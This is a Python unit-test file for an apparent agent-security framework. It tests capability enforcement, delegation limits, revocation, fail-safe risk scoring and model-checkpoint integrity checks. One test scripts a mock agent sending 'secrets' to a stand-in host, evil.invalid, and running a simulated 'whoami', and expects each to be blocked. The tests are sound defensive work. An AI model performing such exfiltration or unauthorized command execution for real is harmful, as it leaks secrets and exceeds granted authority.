"""Phase 3 Security & Model Integrity Boundary Tests.

Explicitly tests all 8 Phase 3 security properties:
1. Unauthorized commands cannot execute.
2. Agents cannot bypass capability checks.
3. Delegated capabilities are properly restricted.
4. Revoked capabilities are checked at execution time.
5. Missing models cause fail-safe denial, not unsafe access.
6. Malformed telemetry or scores fail-safe instead of bypassing security.
7. Model checkpoints are verified before loading (hash, schema, finite weights).
8. Hard policy denials cannot be overridden by ML predictions.
"""
import math
import tempfile
import unittest
from unittest.mock import patch
from pathlib import Path

import joblib
import torch

from src.analyzer.structural import StructuralAnalyzer
from src.dashboard.backend_adapter import execute_scenario, inspect_backend_status
from src.graph.builder import M2MGraphBuilder
from src.ml.inference_v5 import TrustLockGINInferenceV5
from src.ml.integrity import file_sha256, load_hash_manifest, verify_file_integrity
from src.ml.v5_features import CLASS_NAMES, FEATURE_SCHEMA, NODE_DIM, NODE_FEATURES
from src.ml.v5_model import TrustLockGINV5
from src.risk_engine.engine import RiskEngine
from src.scenarios.runner import ScenarioRunner
from src.simulator.agents import PlannerAgent
from src.simulator.tools import MockTools
from src.telemetry.logger import TelemetryLogger
from src.telemetry.schema import OperationType, OutcomeType, TelemetryEvent


class SecurityBoundaryTests(unittest.TestCase):
    def setUp(self):
        self.logger = TelemetryLogger()
        self.tools = MockTools(self.logger)
        self.session = "security-boundary"

    def test_default_v5_and_v7_checkpoints_match_registered_hashes(self):
        manifest = load_hash_manifest()
        for name in (
            "models/trustlock_gin_clean_v5.pth",
            "models/trustlock_gin_clean_v7.pth",
        ):
            path = Path(name)
            expected = manifest[name]
            self.assertEqual(file_sha256(path), expected)
            self.assertEqual(verify_file_integrity(path, require_hash=True), expected)

    def test_malformed_event_identity_is_rejected_before_storage_and_analysis(self):
        invalid_events = []
        for agent_id, metadata in (
            (" ", {}),
            ("worker_agent_a", {"target_agent": []}),
            ("worker_agent_a", {"delegation_authorized": "false"}),
        ):
            invalid_events.append(
                TelemetryEvent(
                    session_id=self.session,
                    agent_id=agent_id,
                    operation=OperationType.AGENT_MESSAGE,
                    metadata=metadata,
                )
            )

        for event in invalid_events:
            with self.subTest(event=event):
                with self.assertRaises((TypeError, ValueError)):
                    self.logger.log(event)
        for field_name, value in (("timestamp", "not-a-timestamp"), ("monotonic_ns", -1)):
            malformed = TelemetryEvent(
                session_id=self.session,
                agent_id="worker_agent_a",
                operation=OperationType.AGENT_MESSAGE,
            )
            setattr(malformed, field_name, value)
            with self.subTest(field_name=field_name):
                with self.assertRaises(ValueError):
                    self.logger.log(malformed)
        self.assertEqual(self.logger.get_all_events(), [])

        malformed = TelemetryEvent(
            session_id=self.session,
            agent_id="worker_agent_a",
            operation=OperationType.AGENT_MESSAGE,
        )
        malformed.metadata = {"target_agent": []}
        with self.assertRaises(ValueError):
            M2MGraphBuilder().build_graph([malformed])
        with self.assertRaises(ValueError):
            StructuralAnalyzer().analyze([malformed])

    def test_logger_assigns_monotonic_timestamps_in_storage_order(self):
        events = [
            TelemetryEvent(
                session_id=self.session,
                agent_id="worker_agent_a",
                operation=OperationType.AGENT_MESSAGE,
            )
            for _ in range(2)
        ]
        with patch(
            "src.telemetry.logger.perf_counter_ns",
            side_effect=(200, 100),
        ):
            for event in events:
                self.logger.log(event)

        stored = self.logger.get_events(self.session)
        self.assertEqual(
            [event.monotonic_ns for event in stored],
            [200, 201],
        )

    def test_dashboard_rejects_explicit_empty_session_and_reports_model_integrity(self):
        for session_id in ("", " \t ", 17):
            with self.subTest(session_id=session_id):
                response = execute_scenario("NORMAL", session_id=session_id)
                self.assertFalse(response["ok"])
                self.assertIn("session_id", response["error"])

        status = inspect_backend_status()
        self.assertTrue(status["semantic_model_integrity_ok"])
        self.assertTrue(status["gin_checkpoint_integrity_ok"])

        with patch.dict("os.environ", {"TRUSTLOCK_GIN_VERSION": "unsupported"}):
            unsupported = inspect_backend_status()
        self.assertFalse(unsupported["gin_version_supported"])
        self.assertFalse(unsupported["gin_checkpoint_exists"])

    def test_1_unauthorized_commands_and_exfiltration_cannot_execute(self):
        res_cmd = self.tools.execute_system_command(
            self.session, "worker_agent_a", "SIMULATED whoami"
        )
        res_exfil = self.tools.exfiltrate_data(
            self.session, "worker_agent_a", "https://evil.invalid", "secrets"
        )
        res_unknown = self.tools.execute_system_command(
            self.session, "unknown_agent", "SIMULATED whoami"
        )
        self.assertEqual(res_cmd["status"], "BLOCKED")
        self.assertEqual(res_exfil["status"], "BLOCKED")
        self.assertEqual(res_unknown["status"], "BLOCKED")
        self.assertFalse(
            self.tools.authorization.is_authorized("worker_agent_b", "unregistered_tool")
        )

    def test_2_agents_cannot_bypass_capability_checks(self):
        # Even if an agent specifies a custom capability check or forged metadata,
        # MockTools checks static allowlist + session revocation before execution.
        self.assertFalse(self.tools.enforcer.is_tool_allowed(self.session, "planner_agent", "write_report"))
        self.assertFalse(self.tools.enforcer.is_tool_allowed(self.session, "worker_agent_a", "execute_system_command"))
        self.assertFalse(self.tools.enforcer.is_tool_allowed(self.session, "", "read_database"))

    def test_3_delegated_capabilities_are_restricted(self):
        ok, reason = self.tools.authorization.validate_delegation(
            "planner_agent", "worker_agent_a", delegated_capabilities=["read:database"]
        )
        self.assertFalse(ok)
        self.assertIn("does not hold", reason)
        denied, _ = self.tools.authorization.validate_delegation(
            "planner_agent", "worker_agent_a", delegated_capabilities=["execute:system_command"]
        )
        self.assertFalse(denied)
        cross_denied, _ = self.tools.authorization.validate_delegation(
            "worker_agent_a", "worker_agent_b"
        )
        self.assertFalse(cross_denied)

        planner = PlannerAgent()
        evt = planner.delegate(
            self.session,
            self.logger,
            target_agent="worker_agent_a",
            requested_capability="delegate:worker_a",
            instructions="Escalation test",
            delegated_capabilities=["execute:system_command"],
        )
        self.assertFalse(evt.granted_capability)
        self.assertEqual(evt.outcome, OutcomeType.BLOCKED)

    def test_4_revoked_capabilities_checked_at_execution_time_despite_normal_ml(self):
        runner = ScenarioRunner(
            scenario_id="revoked-exec-check",
            scenario_name="Revoked execution check",
            scenario_type="NORMAL",
            verbose=False,
        )
        # Force revocation even if RiskEngine returns NORMAL.
        runner.tools.revoke_capability(
            "revoked-exec-check", "worker_agent_b", "execute:system_command"
        )
        blocked = runner.tools.execute_system_command(
            "revoked-exec-check", "worker_agent_b", "SIMULATED command"
        )
        self.assertEqual(blocked["status"], "BLOCKED")

    def test_5_missing_models_cause_fail_safe_not_unsafe_access(self):
        engine = RiskEngine(
            semantic_model_path="models/does_not_exist.joblib",
            gin_checkpoint_path="models/does_not_exist.pth",
        )
        self.assertIsNone(engine.semantic_pipeline)
        self.assertIsNone(engine.gin_inference)
        event = TelemetryEvent(
            session_id=self.session,
            agent_id="worker_agent_a",
            tool_id="read_database",
            operation=OperationType.TOOL_INVOCATION,
            requested_capability="read:database",
            text_context="Normal invoice lookup.",
        )
        struct = StructuralAnalyzer().analyze([event])
        decision = engine.evaluate([event], struct)
        self.assertEqual(decision["decision_mode"], "FAIL_SAFE")
        self.assertEqual(decision["action"], "REVOKE_CAPABILITY")

    def test_6_malformed_telemetry_and_non_finite_scores_fail_safe(self):
        engine = RiskEngine()
        event = TelemetryEvent(
            session_id=self.session,
            agent_id="worker_agent_a",
            tool_id="read_database",
            operation=OperationType.TOOL_INVOCATION,
            requested_capability="read:database",
            text_context="Normal invoice lookup.",
        )
        for bad in (float("nan"), float("inf"), -0.01, 1.01, "0.5"):
            struct = type("BadStruct", (), {"structural_score": bad})()
            res = engine.evaluate([event], struct)
            self.assertEqual(res["decision_mode"], "FAIL_SAFE")
            self.assertEqual(res["action"], "REVOKE_CAPABILITY")

    def test_7_model_checkpoints_verified_before_loading(self):
        model = TrustLockGINV5(NODE_DIM, 64, len(CLASS_NAMES))
        valid_ckpt = {
            "model_state_dict": model.state_dict(),
            "input_dim": NODE_DIM,
            "hidden_dim": 64,
            "num_classes": len(CLASS_NAMES),
            "feature_schema": FEATURE_SCHEMA,
            "node_feature_names": list(NODE_FEATURES),
            "class_names": list(CLASS_NAMES),
        }
        with tempfile.TemporaryDirectory() as tmp:
            ckpt_path = Path(tmp) / "ckpt.pth"
            torch.save(valid_ckpt, ckpt_path)

            # Wrong SHA-256 must fail before loading.
            with self.assertRaises(ValueError):
                TrustLockGINInferenceV5(str(ckpt_path), expected_sha256="0" * 64)

            # Wrong schema must fail.
            bad_schema = dict(valid_ckpt, feature_schema="tampered-schema")
            bad_schema_path = Path(tmp) / "bad_schema.pth"
            torch.save(bad_schema, bad_schema_path)
            with self.assertRaises(ValueError):
                TrustLockGINInferenceV5(
                    str(bad_schema_path),
                    expected_sha256=file_sha256(bad_schema_path),
                )

            for name, metadata in (
                ("missing_classes", {k: v for k, v in valid_ckpt.items() if k != "class_names"}),
                ("wrong_class_order", dict(valid_ckpt, class_names=list(reversed(CLASS_NAMES)))),
            ):
                metadata_path = Path(tmp) / f"{name}.pth"
                torch.save(metadata, metadata_path)
                with self.assertRaises(ValueError):
                    TrustLockGINInferenceV5(
                        str(metadata_path),
                        expected_sha256=file_sha256(metadata_path),
                    )

            # NaN weights must fail.
            nan_state = {k: v.clone() for k, v in model.state_dict().items()}
            first_key = next(iter(nan_state))
            nan_state[first_key].fill_(math.nan)
            nan_path = Path(tmp) / "nan.pth"
            torch.save(dict(valid_ckpt, model_state_dict=nan_state), nan_path)
            with self.assertRaises(ValueError):
                TrustLockGINInferenceV5(
                    str(nan_path),
                    expected_sha256=file_sha256(nan_path),
                )

            # Corrupted joblib semantic artifact must cause RiskEngine fail-safe.
            bad_sem = Path(tmp) / "bad_sem.joblib"
            joblib.dump({"not_a_pipeline": True}, bad_sem)
            engine = RiskEngine(semantic_model_path=str(bad_sem))
            self.assertIsNone(engine.semantic_pipeline)
            self.assertIsNotNone(engine.semantic_error)

    def test_8_hard_policy_denial_overrides_normal_ml_in_real_engine(self):
        engine = RiskEngine()
        events = [
            TelemetryEvent(
                session_id=self.session,
                agent_id="planner_agent",
                operation=OperationType.AGENT_MESSAGE,
                requested_capability="delegate:worker_a",
                text_context="Gather normal financial invoice summary.",
                metadata={"target_agent": "worker_agent_a"},
            ),
            TelemetryEvent(
                session_id=self.session,
                agent_id="worker_agent_a",
                tool_id="execute_system_command",
                operation=OperationType.TOOL_INVOCATION,
                requested_capability="execute:system_command",
                granted_capability=False,
                outcome=OutcomeType.BLOCKED,
                text_context="Routine harmless workflow message.",
            ),
        ]
        struct = StructuralAnalyzer().analyze(events)
        decision = engine.evaluate(events, struct, gin_events=events)
        self.assertEqual(decision["state"], "SUSPICIOUS_EXPLOITATION")
        self.assertEqual(decision["action"], "REVOKE_CAPABILITY")
        self.assertTrue(decision["hard_policy_denial"])


if __name__ == "__main__":
    unittest.main()
